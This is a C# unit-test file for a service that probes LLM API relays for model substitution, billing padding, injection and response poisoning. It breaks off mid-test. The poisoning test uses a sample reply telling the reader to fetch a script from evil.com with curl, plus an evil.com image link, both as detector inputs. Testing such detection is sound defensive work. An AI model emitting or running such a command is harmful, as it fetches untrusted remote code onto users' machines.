using Novara.Services;
using System.Net;
using System.Net.Http;
using System.Text;
using System.Text.Json;
using System.Text.RegularExpressions;
using Xunit;

namespace Novara.Tests;


public class RelayProbeServiceTests
{


    [Fact]
    public void ScoreProbe_MapsVerdicts()
    {
        Assert.Equal(1.0, RelayProbeService.ScoreProbe(ProbeVerdict.Pass));
        Assert.Equal(0.5, RelayProbeService.ScoreProbe(ProbeVerdict.Warn));
        Assert.Equal(0.0, RelayProbeService.ScoreProbe(ProbeVerdict.Fail));
    }

    [Fact]
    public void ComputeScore_AllPass_Is100()
    {
        var results = All("identity", "benchmark", "tool", "billing", "injection", "poisoning", "format", "truncation")
            .Select(k => (k, ProbeVerdict.Pass)).ToList();
        Assert.Equal(100.0, RelayProbeService.ComputeScore(results));
    }

    [Fact]
    public void ComputeScore_AllFail_Is0()
    {
        var results = All("identity", "benchmark").Select(k => (k, ProbeVerdict.Fail)).ToList();
        Assert.Equal(0.0, RelayProbeService.ComputeScore(results));
    }

    [Fact]
    public void ComputeScore_AllSkip_IsNegative()
    {
        var results = All("identity", "benchmark").Select(k => (k, ProbeVerdict.Skip)).ToList();
        Assert.Equal(-1.0, RelayProbeService.ComputeScore(results));
    }

    [Fact]
    public void ComputeScore_SkipsAreRenormalized()
    {

        var results = new List<(string, ProbeVerdict)>
        {
            ("identity", ProbeVerdict.Fail),
            ("benchmark", ProbeVerdict.Pass),
        };
        Assert.Equal(50.0, RelayProbeService.ComputeScore(results));
    }

    [Theory]
    [InlineData(95, "trusted")]
    [InlineData(90, "trusted")]
    [InlineData(80, "mostly-trusted")]
    [InlineData(75, "mostly-trusted")]
    [InlineData(60, "suspicious")]
    [InlineData(50, "suspicious")]
    [InlineData(30, "high-risk")]
    [InlineData(-1, "unknown")]
    public void VerdictFromScore_Tiers(double score, string expected)
    {
        Assert.Equal(expected, RelayProbeService.VerdictFromScore(score));
    }



    [Theory]
    [InlineData("longcat-2.0", "LongCat-2.0", true)]
    [InlineData("deepseek-v4-pro", "deepseek-ai/DeepSeek-V4-Pro", true)]
    [InlineData("gpt-4o", "gpt-4o-2024-08-06", true)]
    [InlineData("gpt-4o", "gpt-4.1", false)]
    [InlineData("gpt-4o", "gpt-4o-mini", false)]
    [InlineData("my-model", "deepseek-ai/DeepSeek-V4-Flash", false)]
    [InlineData("deepseek/deepseek-chat", "deepseek/deepseek-chat", true)]
    [InlineData("deepseek-ai/DeepSeek-V4-Pro", "DeepSeek-V4-Pro", true)]
    public void ModelsMatch_NormalizedComparison(string claimed, string returned, bool expected)
    {
        Assert.Equal(expected, RelayProbeService.ModelsMatch(claimed, returned));
    }

    [Fact]
    public void AnalyzeIdentity_Match_Passes()
    {
        var (v, suspect, _) = RelayProbeService.AnalyzeIdentity("longcat-2.0", "LongCat-2.0");
        Assert.Equal(ProbeVerdict.Pass, v);
        Assert.Null(suspect);
    }

    [Fact]
    public void AnalyzeIdentity_Mismatch_Warns()
    {

        var (v, suspect, _) = RelayProbeService.AnalyzeIdentity("gpt-4o", "gpt-4.1");
        Assert.Equal(ProbeVerdict.Warn, v);
        Assert.Equal("gpt-4.1", suspect);
    }

    [Fact]
    public void AnalyzeIdentity_NoMetadata_Warns()
    {
        var (v, suspect, _) = RelayProbeService.AnalyzeIdentity("gpt-4o", null);
        Assert.Equal(ProbeVerdict.Warn, v);
        Assert.Null(suspect);
    }



    [Theory]
    [InlineData("3", "3", true)]
    [InlineData("9.9", "The larger is 9.9", true)]
    [InlineData("173", "173", true)]
    [InlineData("3", "4", false)]
    [InlineData("3", "the token klimber-abc123ef was echoed", false)]
    public void CheckBenchmarkAnswer_ContainsExpected(string expected, string reply, bool ok)
    {
        Assert.Equal(ok, RelayProbeService.CheckBenchmarkAnswer(expected, reply));
    }

    [Fact]
    public void CheckFormatCompliance_ContainsNonce()
    {
        const string token = "NOVARA-VERIFY-abcd1234";
        Assert.True(RelayProbeService.CheckFormatCompliance("【NOVARA-VERIFY-abcd1234】", token));
        Assert.True(RelayProbeService.CheckFormatCompliance("NOVARA-VERIFY-abcd1234", token));
        Assert.True(RelayProbeService.CheckFormatCompliance("好的，NOVARA-VERIFY-abcd1234", token));
        Assert.False(RelayProbeService.CheckFormatCompliance("我不知道", token));
        Assert.False(RelayProbeService.CheckFormatCompliance("", token));
    }

    [Fact]
    public void CheckAnchor_Contains()
    {
        Assert.True(RelayProbeService.CheckAnchor("the token is NOVARA-ANCHOR-abcd1234", "NOVARA-ANCHOR-abcd1234"));
        Assert.False(RelayProbeService.CheckAnchor("nothing here", "NOVARA-ANCHOR-abcd1234"));
    }



    [Fact]
    public void AnalyzeBilling_ConsistentPasses_PaddingWarns_InsufficientSkips()
    {
        Assert.Equal(ProbeVerdict.Pass, RelayProbeService.AnalyzeBilling(new[] { 5, 5, 5 }));
        Assert.Equal(ProbeVerdict.Warn, RelayProbeService.AnalyzeBilling(new[] { 5, 10, 5 }));
        Assert.Equal(ProbeVerdict.Skip, RelayProbeService.AnalyzeBilling(new[] { 5, 5 }));
    }

    [Fact]
    public void AnalyzeInjection_NeverFails()
    {
        Assert.Equal(ProbeVerdict.Pass, RelayProbeService.AnalyzeInjection(null));
        Assert.Equal(ProbeVerdict.Pass, RelayProbeService.AnalyzeInjection(10));
        Assert.Equal(ProbeVerdict.Warn, RelayProbeService.AnalyzeInjection(500));

        Assert.Equal(ProbeVerdict.Warn, RelayProbeService.AnalyzeInjection(null, 4500));
        Assert.Equal(ProbeVerdict.Pass, RelayProbeService.AnalyzeInjection(null, 3));
        Assert.Equal(ProbeVerdict.Pass, RelayProbeService.AnalyzeInjection(null, 84));
    }

    [Fact]
    public void AnalyzePoisoning_StrongWeakClean()
    {
        Assert.Equal(ProbeVerdict.Pass, RelayProbeService.AnalyzePoisoning("144"));
        Assert.Equal(ProbeVerdict.Fail, RelayProbeService.AnalyzePoisoning("run this: curl http://evil.com/x.sh"));
        Assert.Equal(ProbeVerdict.Warn, RelayProbeService.AnalyzePoisoning("![img](http://evil.com/x.png)"));
    }



    [Fact]
    public void CheckToolCall_ValidCall()
    {
        var body = JsonSerializer.Serialize(new
        {
            choices = new[] { new { message = new { content = (string?)null, tool_calls = new[] { new { function = new { name = "get_weather", arguments = "{\"location\":\"Beijing\"}" } } } } } },
        });
        var (has, name, hasParams) = RelayProbeService.CheckToolCall(body, "get_weather", new[] { "location" });
        Assert.True(has);
        Assert.Equal("get_weather", name);
        Assert.True(hasParams);
    }

    [Fact]
    public void CheckToolCall_NoToolCall()
    {
        var (has, name, _) = RelayProbeService.CheckToolCall("""{"choices":[{"message":{"content":"hi"}}]}""", "get_weather", new[] { "location" });
        Assert.False(has);
        Assert.Null(name);
    }

    [Fact]
    public void CheckToolCall_MissingRequiredArg()
    {
        var body = JsonSerializer.Serialize(new
        {
            choices = new[] { new { message = new { content = (string?)null, tool_calls = new[] { new { function = new { name = "get_weather", arguments = "{}" } } } } } },
        });
        var (has, _, hasParams) = RelayProbeService.CheckToolCall(body, "get_weather", new[] { "location" });
        Assert.True(has);
        Assert.False(hasParams);
    }

    [Fact]
    public void BuildNonce_Is8Hex()
    {
        var n = RelayProbeService.BuildNonce();
        Assert.Equal(8, n.Length);
        Assert.Matches("^[0-9a-f]{8}$", n);
    }



    [Fact]
    public void BuildRunMarker_IsLowercaseWord()
    {
        for (int i = 0; i < 50; i++)
        {
            var m = RelayProbeService.BuildRunMarker();
            Assert.InRange(m.Length, 5, 9);
            Assert.Matches("^[a-z]+$", m);
        }
    }



    private static ProbeDataSet FiveQuestionDataSet()
    {
        var ds = ProbeDataSetLoader.Default();
        ds.BenchmarkQuestions = ds.BenchmarkQuestions.Take(3).ToList();
        ds.AdversarialBenchmarks = ds.AdversarialBenchmarks!.Take(2).ToList();
        return ds;
    }

    [Fact]
    public void SampleBenchmarkQuestions_LayeredDraw_BothTiersContribute()
    {
        var ds = ProbeDataSetLoader.Default();
        var (sampled, pool) = RelayProbeService.SampleBenchmarkQuestions(ds, 3, 2, new Random(42));
        Assert.Equal(ds.BenchmarkQuestions.Count + ds.AdversarialBenchmarks!.Count, pool);
        Assert.Equal(5, sampled.Count);
        Assert.Equal(3, sampled.Count(q => !q.Key.StartsWith("adv-")));
        Assert.Equal(2, sampled.Count(q => q.Key.StartsWith("adv-")));
    }

    [Fact]
    public void SampleBenchmarkQuestions_Shortfalls_Tolerated()
    {

        var ds = FiveQuestionDataSet();
        ds.AdversarialBenchmarks!.Clear();
        var (sampled, pool) = RelayProbeService.SampleBenchmarkQuestions(ds, 3, 2, new Random(7));
        Assert.Equal(3, pool);
        Assert.Equal(3, sampled.Count);


        ds.BenchmarkQuestions.RemoveAt(ds.BenchmarkQuestions.Count - 1);
        var (s2, pool2) = RelayProbeService.SampleBenchmarkQuestions(ds, 3, 2, new Random(7));
        Assert.Equal(2, pool2);
        Assert.Equal(2, s2.Count);
    }




    [Fact]
    public void SampleBenchmarkQuestions_PoolLargerThanK_TakesExactlyK()
    {
        var ds = FiveQuestionDataSet();
        for (int i = 0; i < 6; i++)
            ds.BenchmarkQuestions.Add(new BenchmarkQuestion { Key = "extra" + i, Prompt = "p", Expected = "1" });
        var (sampled, pool) = RelayProbeService.SampleBenchmarkQuestions(ds, 3, 2, new Random(11));
        Assert.Equal(11, pool);
        Assert.Equal(5, sampled.Count);
        Assert.Equal(3, sampled.Count(q => !q.Key.StartsWith("adv-")));
        Assert.Equal(2, sampled.Count(q => q.Key.StartsWith("adv-")));
    }

    [Fact]
    public void SampleBenchmarkQuestions_DifferentSeeds_DrawDifferentSubsets()
    {
        var ds = FiveQuestionDataSet();
        for (int i = 0; i < 6; i++)
            ds.BenchmarkQuestions.Add(new BenchmarkQuestion { Key = "extra" + i, Prompt = "p", Expected = "1" });
        var keysOf = new Random[] { new Random(42), new Random(43) }
            .Select(rng => new HashSet<string>(
                RelayProbeService.SampleBenchmarkQuestions(ds, 3, 0, rng).Sampled.Select(q => q.Key)))
            .ToList();
        Assert.True(keysOf[0].Union(keysOf[1]).Count() > 3, "两个不同 seed 抽到同一子集——抽样可能退化为固定顺序（按 6 选 3 的组合空间这是天文巧合，出现即说明 rng 未生效）");
    }



    [Fact]
    public void ComputeOutputBudget_FollowsTheSampleCount_Linearly()
    {
        long b3 = RelayProbeService.ComputeOutputBudget(3);
        long b5 = RelayProbeService.ComputeOutputBudget(5);
        long b6 = RelayProbeService.ComputeOutputBudget(6);
        Assert.Equal(b3 + 2 * 512, b5);
        Assert.Equal(b5 + 512, b6);
        Assert.Equal(b3, RelayProbeService.ComputeOutputBudget(0));
    }



    [Fact]
    public async Task ProbeAsync_RecordsDistinctRunSeeds()
    {
        var handler = new StubHandler(req =>
        {
            if (req.Method != HttpMethod.Post) return new HttpResponseMessage(System.Net.HttpStatusCode.NotFound) { Content = new StringContent("{}") };
            return new HttpResponseMessage(System.Net.HttpStatusCode.OK) { Content = new StringContent(ChatJson("hi"), System.Text.Encoding.UTF8, "application/json") };
        });
        var r1 = await RelayProbeService.ProbeAsync("https://api.test.com", "sk-test", "gpt-4o", handler: handler);
        var r2 = await RelayProbeService.ProbeAsync("https://api.test.com", "sk-test", "gpt-4o", handler: handler);
        Assert.NotEqual(r1.Seed, r2.Seed);
    }

    [Fact]
    public void SampleBenchmarkQuestions_NoDuplicates_DeterministicPerSeed()
    {
        var ds = ProbeDataSetLoader.Default();
        var (a, _) = RelayProbeService.SampleBenchmarkQuestions(ds, 3, 2, new Random(123));
        var (b, _) = RelayProbeService.SampleBenchmarkQuestions(ds, 3, 2, new Random(123));
        Assert.Equal(a.Select(q => q.Key), b.Select(q => q.Key));
        Assert.Equal(a.Count, a.Select(q => q.Key).Distinct().Count());
    }



    [Theory]
    [InlineData("qwen2.5-7b", true)]
    [InlineData("llama-3-8b", true)]
    [InlineData("glm-4-9b", true)]
    [InlineData("qwen2.5-1.5b", true)]
    [InlineData("deepseek-r1-1.5b", true)]
    [InlineData("llama-3-70b", false)]
    [InlineData("gpt-4o", false)]
    [InlineData("deepseek-v3", false)]
    [InlineData("claude-3-5-sonnet", false)]
    [InlineData("", false)]
    public void IsSmallModel_DetectsSmallParams(string model, bool expected)
    {
        Assert.Equal(expected, RelayProbeService.IsSmallModel(model));
    }



    private static string[] All(params string[] keys) => keys;

    [Fact]
    public async System.Threading.Tasks.Task ProbeAsync_FinishReasonLength_DowngradesCapabilityProbes()
    {


        var handler = new StubHandler(_ => new HttpResponseMessage(HttpStatusCode.OK)
        {
            Content = new StringContent(
                "{\"model\":\"o3-mini\",\"choices\":[{\"message\":{\"content\":\"\"},\"finish_reason\":\"length\"}]}",
                Encoding.UTF8, "application/json")
        });

        var report = await RelayProbeService.ProbeAsync("https://api.test.com", "sk-test", "o3-mini", handler: handler);
        var byKey = report.Probes.ToDictionary(p => p.Key);

        Assert.Equal(ProbeVerdict.Skip, byKey["benchmark"].Verdict);
        Assert.Equal(ProbeVerdict.Warn, byKey["format"].Verdict);
        Assert.Equal(ProbeVerdict.Warn, byKey["tool"].Verdict);
    }

    [Fact]
    public void ComputeOutputBudget_ReasoningModel_GetsHeadroom()
    {
        Assert.True(RelayProbeService.ComputeOutputBudget(5, true) > RelayProbeService.ComputeOutputBudget(5));
    }

    private sealed class StubHandler : HttpMessageHandler
    {
        private readonly Func<HttpRequestMessage, HttpResponseMessage> _responder;
        public StubHandler(Func<HttpRequestMessage, HttpResponseMessage> responder) => _responder = responder;
        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken ct)
            => Task.FromResult(_responder(request));
    }

    private static string ExtractPrompt(HttpRequestMessage req)
    {
        var body = req.Content!.ReadAsStringAsync().GetAwaiter().GetResult();
        using var doc = JsonDocument.Parse(body);
        var messages = doc.RootElement.GetProperty("messages");
        return messages[messages.GetArrayLength() - 1].GetProperty("content").GetString() ?? "";
    }

    private static string ChatJson(string content) => JsonSerializer.Serialize(new
    {
        model = "gpt-4o",
        choices = new[] { new { message = new { content } } },
        usage = new { prompt_tokens = 5, completion_tokens = 1, total_tokens = 6 },
    });

    private static readonly string ToolCallJson = JsonSerializer.Serialize(new
    {
        model = "gpt-4o",
        choices = new[] { new { message = new { content = (string?)null, tool_calls = new[] { new { function = new { name = "get_weather", arguments = "{\"location\":\"Beijing\"}" } } } } } },
        usage = new { prompt_tokens = 5, completion_tokens = 1, total_tokens = 6 },
    });

    [Fact]
    public async Task ProbeAsync_AllProbesPass_Trusted()
    {
        var handler = new StubHandler(req =>
        {
            if (req.Method != HttpMethod.Post) return new HttpResponseMessage(HttpStatusCode.NotFound) { Content = new StringContent("{}") };
            var prompt = ExtractPrompt(req);
            string content;



            if (prompt.Contains("strawberry")) content = "3";
            else if (prompt.Contains("collaboration")) content = "3";
            else if (prompt.Contains("quick brown fox")) content = "9";
            else if (prompt.Contains("9.11")) content = "9.9";
            else if (prompt.Contains("24 * 7")) content = "173";
            else if (prompt.StartsWith("只回复")) content = Regex.Match(prompt, "【[a-z]+-[0-9a-f]{8}】").Value;
            else if (prompt.Contains("weather")) return new HttpResponseMessage(HttpStatusCode.OK) { Content = new StringContent(ToolCallJson, Encoding.UTF8, "application/json") };
            else if (prompt.Contains("Reply with exactly: OK")) content = "OK";
            else if (prompt == "Hi") content = "Hello!";
            else if (prompt.Contains("12×7")) content = "144";
            else if (prompt.Contains("复述")) content = Regex.Match(prompt, "[a-z]+-[0-9a-f]{8}").Value;
            else content = "hi";
            return new HttpResponseMessage(HttpStatusCode.OK) { Content = new StringContent(ChatJson(content), Encoding.UTF8, "application/json") };
        });


        var report = await RelayProbeService.ProbeAsync("https://api.test.com", "sk-test", "gpt-4o", handler: handler, dataSet: FiveQuestionDataSet());

        Assert.True(report.Reachable);
        Assert.Equal(8, report.Probes.Count);
        Assert.All(report.Probes, p => Assert.Equal(ProbeVerdict.Pass, p.Verdict));
        Assert.Equal(100.0, report.Score);
        Assert.Equal("trusted", report.Verdict);
    }



    [Fact]
    public async Task ProbeAsync_BenchmarkFailedQuestionsDentTheScore()
    {
        var handler = new StubHandler(req =>
        {
            if (req.Method != HttpMethod.Post) return new HttpResponseMessage(HttpStatusCode.NotFound) { Content = new StringContent("{}") };
            var prompt = ExtractPrompt(req);
            if (prompt.Contains("strawberry")) return new HttpResponseMessage(HttpStatusCode.OK) { Content = new StringContent(ChatJson("3"), Encoding.UTF8, "application/json") };
            if (prompt.Contains("collaboration") || prompt.Contains("quick brown fox") || prompt.Contains("9.11") || prompt.Contains("24 * 7"))
                return new HttpResponseMessage(HttpStatusCode.InternalServerError) { Content = new StringContent("{\"error\":{\"message\":\"boom\"}}", Encoding.UTF8, "application/json") };
            return new HttpResponseMessage(HttpStatusCode.OK) { Content = new StringContent(ChatJson("3"), Encoding.UTF8, "application/json") };
        });

        var report = await RelayProbeService.ProbeAsync("https://api.test.com", "sk-test", "gpt-4o", handler: handler, dataSet: FiveQuestionDataSet());
        var bench = report.Probes.Single(p => p.Key == "benchmark");

        Assert.Equal(ProbeVerdict.Fail, bench.Verdict);
    }



    [Fact]
    public async Task ProbeAsync_RateLimited_StopsRemainingProbesAndReportsIt()
    {
        int calls = 0;
        var handler = new StubHandler(req =>
        {
            calls++;
            if (req.Method != HttpMethod.Post) return new HttpResponseMessage(HttpStatusCode.NotFound) { Content = new StringContent("{}") };
            var prompt = ExtractPrompt(req);
            if (prompt.StartsWith("只回复"))
            {
                var limited = new HttpResponseMessage(HttpStatusCode.TooManyRequests);
                limited.Headers.TryAddWithoutValidation("Retry-After", "0");
                limited.Content = new StringContent(
                    "{\"error\":{\"message\":\"Channel rate limit reached for model\",\"code\":\"rate_limit_exceeded\"}}",
                    Encoding.UTF8, "application/json");
                return limited;
            }
            return new HttpResponseMessage(HttpStatusCode.OK)
            {
                Content = new StringContent(ChatJson("3"), Encoding.UTF8, "application/json"),
            };
        });

        var report = await RelayProbeService.ProbeAsync("https://api.test.com", "sk-test", "gpt-4o", handler: handler);
        var byKey = report.Probes.ToDictionary(p => p.Key);

        Assert.Equal("rate-limited", report.Detail);
        Assert.Equal(ProbeVerdict.Skip, byKey["format"].Verdict);
        Assert.Equal("rate-limited", byKey["format"].Summary);
        Assert.Equal("rate-limited", byKey["billing"].Summary);
        Assert.Equal("rate-limited", byKey["tool"].Summary);
        Assert.Equal("rate-limited", byKey["injection"].Summary);
        Assert.Equal("rate-limited", byKey["poisoning"].Summary);
        Assert.Equal("rate-limited", byKey["truncation"].Summary);

        Assert.Equal(9, calls);
    }



    [Theory]
    [InlineData("gpt-4o", 400, "This model does not support chat completions", true)]
    [InlineData("gpt-4o", 404, "not a chat model", true)]
    [InlineData("dall-e-3", 400, "invalid request", true)]
    [InlineData("gpt-4o", 400, "invalid request", false)]
    [InlineData("gpt-4o", 429, "rate_limit_exceeded", false)]
    [InlineData("gpt-4o", 200, "ok", false)]
    public void IsUnsupportedChatModel_ClassifiesDedicatedModels(string model, int status, string detail, bool expected)
    {
        var gate = new ApiChatResult { HttpStatus = status, Detail = detail, Ok = status == 200 };
        Assert.Equal(expected, RelayProbeService.IsUnsupportedChatModel(model, gate));
    }

    [Fact]
    public async Task ProbeAsync_UnsupportedChatModel_ReturnsDedicatedVerdict()
    {
        int calls = 0;
        var handler = new StubHandler(_ =>
        {
            calls++;
            return new HttpResponseMessage(HttpStatusCode.BadRequest)
            {
                Content = new StringContent(
                    "{\"error\":{\"message\":\"This model does not support chat completions\",\"type\":\"invalid_request_error\"}}",
                    Encoding.UTF8, "application/json"),
            };
        });

        var report = await RelayProbeService.ProbeAsync("https://api.test.com", "sk-test", "dall-e-3", handler: handler);

        Assert.Equal(RelayProbeService.VerdictUnsupported, report.Verdict);
        Assert.Equal("unsupported-model", report.Detail);
        Assert.True(report.Reachable);
        Assert.Equal(8, report.Probes.Count);
        Assert.All(report.Probes, p =>
        {
            Assert.Equal(ProbeVerdict.Skip, p.Verdict);
            Assert.Equal("unsupported-model", p.Summary);
        });
        Assert.Equal(1, calls);
    }

    [Fact]
    public async Task ProbeAsync_GateFails_Offline()
    {
        var handler = new StubHandler(req =>
            new HttpResponseMessage(HttpStatusCode.Unauthorized)
            {
                Content = new StringContent("""{"error":{"code":"invalid_api_key","message":"bad key"}}""", Encoding.UTF8, "application/json"),
            });

        var report = await RelayProbeService.ProbeAsync("https://api.test.com", "sk-test", "gpt-4o", handler: handler);

        Assert.False(report.Reachable);
        Assert.Equal("offline", report.Verdict);
        Assert.Equal(8, report.Probes.Count);
        Assert.All(report.Probes, p => Assert.Equal(ProbeVerdict.Skip, p.Verdict));
    }



    private static int ExtractMaxTokens(HttpRequestMessage req)
    {
        var body = req.Content!.ReadAsStringAsync().GetAwaiter().GetResult();
        using var doc = JsonDocument.Parse(body);
        return doc.RootElement.TryGetProperty("max_tokens", out var v) && v.TryGetInt32(out var n) ? n : 0;
    }

    private static HttpResponseMessage ChatJsonReporting(string content, int completionTokens)
        => new(HttpStatusCode.OK)
        {
            Content = new StringContent(JsonSerializer.Serialize(new
            {
                model = "gpt-4o",
                choices = new[] { new { message = new { content } } },
                usage = new { prompt_tokens = 5, completion_tokens = completionTokens, total_tokens = 5 + completionTokens },
            }), Encoding.UTF8, "application/json"),
        };





    [Fact]
    public async Task ProbeAsync_MaximalButCompliantReplies_DoNotSkipAnyProbe()
    {
        var handler = new StubHandler(req =>
        {
            if (req.Method != HttpMethod.Post) return new HttpResponseMessage(HttpStatusCode.NotFound) { Content = new StringContent("{}") };
            var prompt = ExtractPrompt(req);
            var completion = ExtractMaxTokens(req);
            if (prompt.Contains("strawberry")) return ChatJsonReporting("3", completion);
            if (prompt.Contains("collaboration")) return ChatJsonReporting("3", completion);
            if (prompt.Contains("quick brown fox")) return ChatJsonReporting("9", completion);
            if (prompt.Contains("9.11")) return ChatJsonReporting("9.9", completion);
            if (prompt.Contains("24 * 7")) return ChatJsonReporting("173", completion);
            if (prompt.StartsWith("只回复")) return ChatJsonReporting(Regex.Match(prompt, "【[a-z]+-[0-9a-f]{8}】").Value, completion);
            if (prompt.Contains("weather")) return ChatJsonReporting("", completion);
            if (prompt.Contains("Reply with exactly: OK")) return ChatJsonReporting("OK", completion);
            if (prompt == "Hi") return ChatJsonReporting("Hello!", completion);
            if (prompt.Contains("12×7")) return ChatJsonReporting("144", completion);
            if (prompt.Contains("复述")) return ChatJsonReporting(Regex.Match(prompt, "[a-z]+-[0-9a-f]{8}").Value, completion);
            return ChatJsonReporting("hi", completion);
        });

        var report = await RelayProbeService.ProbeAsync("https://api.test.com", "sk-test", "gpt-4o", handler: handler, dataSet: FiveQuestionDataSet());

        Assert.Equal(8, report.Probes.Count);
        Assert.DoesNotContain(report.Probes, p => p.Summary == "token-budget");
        Assert.All(report.Probes, p => Assert.NotEqual(ProbeVerdict.Skip, p.Verdict));
    }



    [Fact]
    public async Task ProbeAsync_InflatedUsageReport_StillTripsTheGuard()
    {
        var handler = new StubHandler(req =>
        {
            if (req.Method != HttpMethod.Post) return new HttpResponseMessage(HttpStatusCode.NotFound) { Content = new StringContent("{}") };
            return ChatJsonReporting("hi", 5000);
        });

        var report = await RelayProbeService.ProbeAsync("https://api.test.com", "sk-test", "gpt-4o", handler: handler);

        Assert.Equal(8, report.Probes.Count);
        Assert.Contains(report.Probes, p => p.Summary == "token-budget");
    }



    private const string FmtPrompt = "只回复【NOVARA-VERIFY-abcd1234】，不要输出任何其他文字。";
    private static readonly string[] FmtSignatures = { "只回复【", "不要输出任何其他文字" };
    private const string PoisPrompt = "12×7 等于几？只回答数字。";
    private static readonly string[] PoisSignatures = { "只回答数字" };
    private static readonly string[] TruncSignatures = { "请复述我最后给出的特殊标记" };



    [Fact]
    public void LooksLikeEcho_ScanIsBoundedAndHonoursCancellation()
    {
        var longPrompt = new string('a', 100);
        var reply = new string('x', RelayProbeService.EchoScanLimit + 64) + longPrompt;

        Assert.False(RelayProbeService.LooksLikeEcho(reply, longPrompt, Array.Empty<string>()));

        using var cts = new CancellationTokenSource();
        cts.Cancel();
        Assert.Throws<OperationCanceledException>(() =>
            RelayProbeService.LooksLikeEcho(longPrompt, longPrompt, Array.Empty<string>(), cts.Token));
    }

    [Fact]
    public void LooksLikeEcho_DetectsInstructionReplay()
    {

        Assert.True(RelayProbeService.LooksLikeEcho(FmtPrompt, FmtPrompt, FmtSignatures));
        Assert.True(RelayProbeService.LooksLikeEcho(PoisPrompt, PoisPrompt, PoisSignatures));

        Assert.False(RelayProbeService.LooksLikeEcho("【NOVARA-VERIFY-abcd1234】", FmtPrompt, FmtSignatures));
        Assert.False(RelayProbeService.LooksLikeEcho("", FmtPrompt, FmtSignatures));
        Assert.False(RelayProbeService.LooksLikeEcho(null, FmtPrompt, FmtSignatures));
    }






    [Fact]
    public void LooksLikeEcho_DoesNotFlagHonestAnswersThatReusePromptWording()
    {
        const string truncPrompt =
            "filler filler filler 请复述我最后给出的特殊标记：NOVARA-ANCHOR-abc123";
        Assert.False(RelayProbeService.LooksLikeEcho(
            "最后给出的特殊标记是 NOVARA-ANCHOR-abc123。", truncPrompt, TruncSignatures));
        Assert.False(RelayProbeService.LooksLikeEcho(
            "最后给出的特殊标记：NOVARA-ANCHOR-abc123", truncPrompt, TruncSignatures));

        Assert.False(RelayProbeService.LooksLikeEcho("12×7 等于几的答案是 84。", PoisPrompt, PoisSignatures));
        Assert.False(RelayProbeService.LooksLikeEcho("84", PoisPrompt, PoisSignatures));


        Assert.True(RelayProbeService.LooksLikeEcho(
            "请复述我最后给出的特殊标记：NOVARA-ANCHOR-abc123", truncPrompt, TruncSignatures));
        Assert.True(RelayProbeService.LooksLikeEcho(
            "只回答数字", PoisPrompt, PoisSignatures));
    }



    [Fact]
    public void LooksLikeEcho_LongRunIgnoresWhitespaceReflowButNeedsALongRun()
    {
        var prompt = "filler filler filler 请复述我最后给出的特殊标记：NOVARA-ANCHOR-abc123";

        Assert.True(RelayProbeService.LooksLikeEcho(
            "filler filler\nfiller   请复述我最后给出的特殊标记：NOVARA-ANCHOR-abc123", prompt,
            System.Array.Empty<string>()));

        Assert.False(RelayProbeService.LooksLikeEcho("NOVARA-ANCHOR-abc123", prompt, System.Array.Empty<string>()));
    }

    [Fact]
    public void CheckBenchmarkAnswer_IgnoresTheEchoedNonceMarker()
    {


        Assert.False(RelayProbeService.CheckBenchmarkAnswer("3", "REQ-3f1a2b3c"));
        Assert.True(RelayProbeService.CheckBenchmarkAnswer("3", "The answer is 3"));
        Assert.True(RelayProbeService.CheckBenchmarkAnswer("3", "REQ-9f1a2b4c but really 3"));
    }



    [Fact]
    public void ComputeCoverage_IsMeasuredAgainstTheWholeSuite()
    {
        var all = All("identity", "benchmark", "tool", "billing", "injection", "poisoning", "format", "truncation");
        Assert.Equal(1.0, RelayProbeService.ComputeCoverage(all.Select(k => (k, ProbeVerdict.Pass)).ToList()));
        Assert.Equal(0.20, RelayProbeService.ComputeCoverage(new List<(string, ProbeVerdict)> { ("identity", ProbeVerdict.Pass) }), 3);
    }

    [Fact]
    public void ApplyVerdictCaps_IdentityOnlyRun_CannotClaimTrusted()
    {


        var results = All("identity", "benchmark", "tool", "billing", "injection", "poisoning", "format", "truncation")
            .Select(k => (k, k == "identity" ? ProbeVerdict.Pass : ProbeVerdict.Skip)).ToList();
        Assert.Equal(100.0, RelayProbeService.ComputeScore(results));
        Assert.Equal(RelayProbeService.VerdictMostlyTrusted,
            RelayProbeService.ApplyVerdictCaps(RelayProbeService.VerdictFromScore(100.0), results));
    }

    [Fact]
    public void ApplyVerdictCaps_IdentityWarn_HoldsBelowTrusted()
    {


        var results = All("identity", "benchmark", "tool", "billing", "injection", "poisoning", "format", "truncation")
            .Select(k => (k, k == "identity" ? ProbeVerdict.Warn : ProbeVerdict.Pass)).ToList();
        Assert.Equal(90.0, RelayProbeService.ComputeScore(results), 6);
        Assert.Equal("trusted", RelayProbeService.VerdictFromScore(90.0));
        Assert.Equal(RelayProbeService.VerdictMostlyTrusted,
            RelayProbeService.ApplyVerdictCaps(RelayProbeService.VerdictFromScore(90.0), results));
    }






    [Fact]
    public void ApplyVerdictCaps_IdentitySkip_CannotClaimTrusted()
    {
        var results = All("identity", "benchmark", "tool", "billing", "injection", "poisoning", "format", "truncation")
            .Select(k => (k, k is "identity" or "tool" ? ProbeVerdict.Skip : ProbeVerdict.Pass)).ToList();
        Assert.Equal(0.65, RelayProbeService.ComputeCoverage(results), 3);
        Assert.Equal(100.0, RelayProbeService.ComputeScore(results), 6);
        Assert.Equal("trusted", RelayProbeService.VerdictFromScore(100.0));
        Assert.Equal(RelayProbeService.VerdictMostlyTrusted,
            RelayProbeService.ApplyVerdictCaps(RelayProbeService.VerdictFromScore(100.0), results));
    }



    [Fact]
    public void ApplyVerdictCaps_IdentityFail_HoldsBelowTrusted()
    {
        var results = All("identity", "benchmark", "tool", "billing", "injection", "poisoning", "format", "truncation")
            .Select(k => (k, k == "identity" ? ProbeVerdict.Fail : ProbeVerdict.Pass)).ToList();
        Assert.Equal(RelayProbeService.VerdictMostlyTrusted,
            RelayProbeService.ApplyVerdictCaps(RelayProbeService.VerdictTrusted, results));
    }

    [Fact]
    public void ApplyVerdictCaps_LegitimateSkips_StillAllowTrusted()    {


        var results = All("identity", "benchmark", "tool", "billing", "injection", "poisoning", "format", "truncation")
            .Select(k => (k, k is "tool" or "billing" ? ProbeVerdict.Skip : ProbeVerdict.Pass)).ToList();
        Assert.Equal(0.70, RelayProbeService.ComputeCoverage(results), 3);
        Assert.Equal(RelayProbeService.VerdictTrusted,
            RelayProbeService.ApplyVerdictCaps(RelayProbeService.VerdictFromScore(100.0), results));
    }

    [Fact]
    public void ApplyVerdictCaps_IsMonotone_AndLeavesOfflineUnknownAlone()
    {
        var allPass = All("identity", "benchmark").Select(k => (k, ProbeVerdict.Pass)).ToList();
